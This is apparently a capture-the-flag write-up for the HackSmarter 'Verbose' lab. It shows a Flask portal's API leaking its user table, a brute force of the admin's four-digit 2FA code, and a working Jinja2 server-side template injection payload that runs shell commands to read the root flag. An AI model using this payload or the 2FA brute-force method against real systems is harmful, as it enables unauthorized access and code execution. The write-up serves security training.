---
title: "HackSmarter: Verbose"
categories: ctf
tags: [web, api, flask, ssti, 2fa-bypass]
ctf:
  platform: HackSmarter
  machine: Verbose
  os: Web
  foothold: API endpoint leaks user credentials, 2FA brute-forced
  privesc: SSTI remote code execution as admin
summary: >-
  A Flask/Werkzeug portal exposes an API endpoint that leaks the full user table, including credentials and a 2FA code. After brute-forcing the admin account's four-digit 2FA, we log in as administrator and find server-side template injection in several input fields, which gives remote code execution and the root flag.
---

{% raw %}

* TOC
{:toc}

## Recon

A port scan shows SSH on 22 and an HTTP service on 80 served by Werkzeug (Flask) titled "Hack Smarter Portal", which redirects to `/login`.

```
PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 62 OpenSSH 9.6p1 Ubuntu 3ubuntu13.14 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    syn-ack ttl 62 Werkzeug httpd 3.1.5 (Python 3.12.3)
|_http-title: Hack Smarter Portal
|_Requested resource was /login
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

With only SSH and a web application exposed, this is clearly a web exploitation target.

## Initial foothold

After registering an account, browsing the site through an intercepting proxy surfaces a messages tab that performs a username query, returning lines like:

```
No messages from tony
No messages from johnny
No messages from student
No messages from tim
```

Forwarding the request to the message endpoint reveals an API that returns the entire user table, including credentials and roles:

```json
[
  { "email": "tony@hacksmarter.local",    "id": 1, "mfa": null,   "password": "REDACTED", "role": "user",  "username": "tony" },
  { "email": "johnny@hacksmarter.local",  "id": 2, "mfa": null,   "password": "REDACTED", "role": "user",  "username": "johnny" },
  { "email": "admin@hacksmarter.local",   "id": 3, "mfa": "9160", "password": "REDACTED", "role": "admin", "username": "admin" },
  { "email": "student@hacksmarter.local", "id": 4, "mfa": null,   "password": "REDACTED", "role": "user",  "username": "student" },
  { "email": "tim@timrocks.com",          "id": 5, "mfa": null,   "password": "REDACTED", "role": "user",  "username": "tim" }
]
```

The catch is that the admin account is protected by 2FA. We bypass it by capturing the verification request and replaying it with every four-digit code (0 to 9999). Caido's Automate is preferred here over Burp Suite Community, which rate-limits the Intruder, as it offers easier thread control and speed. Inserting the code as the payload and sorting the results by response length isolates the valid code:

```
Status: 302 | Length: 579 | Payload: 9160
```

That logs us in as admin.

## Privilege escalation

Logged in as admin, testing payloads across the various input fields reveals server-side template injection (SSTI) in three places:

1. Profile phone number
2. Message content (a message sent to ourselves)
3. File upload

Because the app renders Jinja2 templates with user input, we can break out to Python and read the flag:

```
{{config.__class__.__init__.__globals__['os'].popen('cat /root/root.txt').read()}}
```

Delivering this via message content returns the root flag, confirming remote code execution:

```
admin: HSM{...}
```

## References

- [Server-Side Template Injection (PortSwigger)](https://portswigger.net/web-security/server-side-template-injection)
- [Jinja2 SSTI (HackTricks)](https://book.hacktricks.xyz/pentesting-web/ssti-server-side-template-injection)

{% endraw %}
